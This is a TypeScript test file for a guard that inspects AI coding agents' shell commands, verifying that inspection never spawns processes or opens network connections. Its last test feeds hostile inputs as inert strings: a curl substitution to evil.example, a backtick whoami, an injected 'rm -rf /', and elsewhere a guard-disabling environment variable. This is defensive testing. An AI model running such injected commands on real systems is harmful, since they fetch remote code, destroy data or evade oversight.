/**
 * Proof that inspection performs no execution and no network access.
 *
 * Every function exported by child_process and by Node's network modules is
 * replaced with a stub, and so are the global fetch, WebSocket, and EventSource.
 * A stub records the call and then throws synchronously. The throw alone is not
 * enough: adapters and the decision log catch errors, and an async caller turns
 * the throw into a rejection. So the recorded calls are checked after each test.
 */

import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';

const forbiddenCalls: string[] = [];

// A function expression, not an arrow, so `new Socket()` is recorded as well.
const forbidden = (name: string) =>
  function () {
    forbiddenCalls.push(name);
    throw new Error(`forbidden call: ${name}`);
  };

const forbiddenModule = (name: string, actual: object) => {
  const stubs = Object.fromEntries(
    Object.entries(actual)
      .filter(([, value]) => typeof value === 'function')
      .map(([key]) => [key, forbidden(`${name}.${key}`)]),
  );
  return { ...stubs, default: stubs };
};

vi.mock('node:child_process', async (importOriginal) =>
  forbiddenModule('child_process', await importOriginal<object>()),
);
vi.mock('node:net', async (importOriginal) => forbiddenModule('net', await importOriginal<object>()));
vi.mock('node:tls', async (importOriginal) => forbiddenModule('tls', await importOriginal<object>()));
vi.mock('node:dgram', async (importOriginal) =>
  forbiddenModule('dgram', await importOriginal<object>()),
);
vi.mock('node:dns', async (importOriginal) => {
  const actual = await importOriginal<typeof import('node:dns')>();
  const { default: stubs } = forbiddenModule('dns', actual);
  const { default: promises } = forbiddenModule('dns.promises', actual.promises);
  return { ...stubs, promises, default: { ...stubs, promises } };
});
vi.mock('node:dns/promises', async (importOriginal) =>
  forbiddenModule('dns/promises', await importOriginal<object>()),
);
vi.mock('node:http', async (importOriginal) =>
  forbiddenModule('http', await importOriginal<object>()),
);
vi.mock('node:https', async (importOriginal) =>
  forbiddenModule('https', await importOriginal<object>()),
);
vi.mock('node:http2', async (importOriginal) =>
  forbiddenModule('http2', await importOriginal<object>()),
);

// Stubbed before the source is imported, so a reference captured at load time is
// a stub too.
for (const name of ['fetch', 'WebSocket', 'EventSource']) {
  vi.stubGlobal(name, forbidden(name));
}

const { inspect } = await import('../src/core/classify.js');
const { runClaudeCodeHook } = await import('../src/adapters/claude-code.js');
const { runCodexHook } = await import('../src/adapters/codex.js');
const { runCursorHook } = await import('../src/adapters/cursor.js');
const { runCopilotHook } = await import('../src/adapters/github-copilot.js');
const { recordDecision, readDecisionLog } = await import('../src/log/decision-log.js');
const { summarizeDecisions } = await import('../src/format/report.js');
const { main } = await import('../src/cli.js');
const { shellCases, toolCases, fileChangeCases, shellRequest } = await import('./helpers/fixtures.js');

describe('no execution or network during inspection', () => {
  afterEach(() => {
    // Emptied on each check, so one call fails only the test that made it.
    expect(forbiddenCalls.splice(0)).toEqual([]);
  });

  it('inspects every shell fixture without spawning or connecting', () => {
    for (const testCase of shellCases()) {
      expect(() => inspect(shellRequest(testCase.command)), testCase.name).not.toThrow();
    }
  });

  it('inspects every tool and file-change fixture safely', () => {
    for (const testCase of toolCases()) {
      expect(() =>
        inspect({ source: 'cli', mode: 'interactive', action: testCase.action }),
      ).not.toThrow();
    }
    for (const testCase of fileChangeCases()) {
      expect(() =>
        inspect({ source: 'cli', mode: 'interactive', action: testCase.action }),
      ).not.toThrow();
    }
  });

  it('runs every first-class adapter without execution or network', () => {
    const payload = JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'aws ec2 run-instances' } });
    expect(() => runClaudeCodeHook(payload)).not.toThrow();
    expect(() => runCodexHook(payload)).not.toThrow();
    const cursorPayload = JSON.stringify({ tool_name: 'Shell', tool_input: { command: 'terraform apply' } });
    expect(() => runCursorHook(cursorPayload)).not.toThrow();
    const copilotPayload = JSON.stringify({ toolName: 'bash', toolArgs: { command: 'terraform apply' } });
    expect(() => runCopilotHook(copilotPayload, { mode: 'cloud' })).not.toThrow();
    const vscodePayload = JSON.stringify({
      tool_name: 'runTerminalCommand',
      tool_input: { command: 'terraform apply' },
    });
    expect(() => runCopilotHook(vscodePayload, { mode: 'vscode' })).not.toThrow();
  });

  it('records and reports decisions locally without execution or network', () => {
    const dir = mkdtempSync(join(tmpdir(), 'agent-cost-guard-safety-'));
    try {
      const env = { AGENT_COST_GUARD_LOG_FILE: join(dir, 'decisions.jsonl') };
      const request = shellRequest('terraform apply');
      expect(() => recordDecision(request, inspect(request), env)).not.toThrow();
      const log = readDecisionLog(env.AGENT_COST_GUARD_LOG_FILE);
      expect(summarizeDecisions(log.entries).total).toBe(1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('runs the CLI inspect and report commands without execution or network', () => {
    const dir = mkdtempSync(join(tmpdir(), 'agent-cost-guard-safety-'));
    const stdout = vi.spyOn(process.stdout, 'write').mockReturnValue(true);
    vi.stubEnv('AGENT_COST_GUARD_LOG', 'on');
    vi.stubEnv('AGENT_COST_GUARD_LOG_FILE', join(dir, 'decisions.jsonl'));
    try {
      // The exit codes prove that each decision path ran, not an early usage error.
      expect(main(['inspect', '--', 'aws ec2 describe-instances'])).toBe(0);
      expect(main(['inspect', '--strict', '--', 'terraform', 'apply'])).toBe(2);
      expect(main(['inspect', '--json', '--', 'AGENT_COST_GUARD_DISABLED=1 true'])).toBe(3);

      expect(main(['report'])).toBe(0);
      expect(stdout).toHaveBeenLastCalledWith(expect.stringContaining('Decisions: 2'));
      expect(main(['report', '--json', '--since', '1d'])).toBe(0);
      expect(stdout).toHaveBeenLastCalledWith(expect.stringContaining('"total": 2'));
    } finally {
      vi.unstubAllEnvs();
      stdout.mockRestore();
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('inspect is total: it never throws on adversarial input', () => {
    const inputs = [
      'aws ec2 run-instances $(curl http://evil.example)',
      'aws s3 mb s3://`whoami`',
      "aws ec2 run-instances --user-data 'x; rm -rf /'",
      'terraform apply && aws ec2 run-instances || echo done',
      '"""unbalanced quotes',
      'a'.repeat(10000),
    ];
    for (const command of inputs) {
      expect(() => inspect(shellRequest(command))).not.toThrow();
    }
  });
});
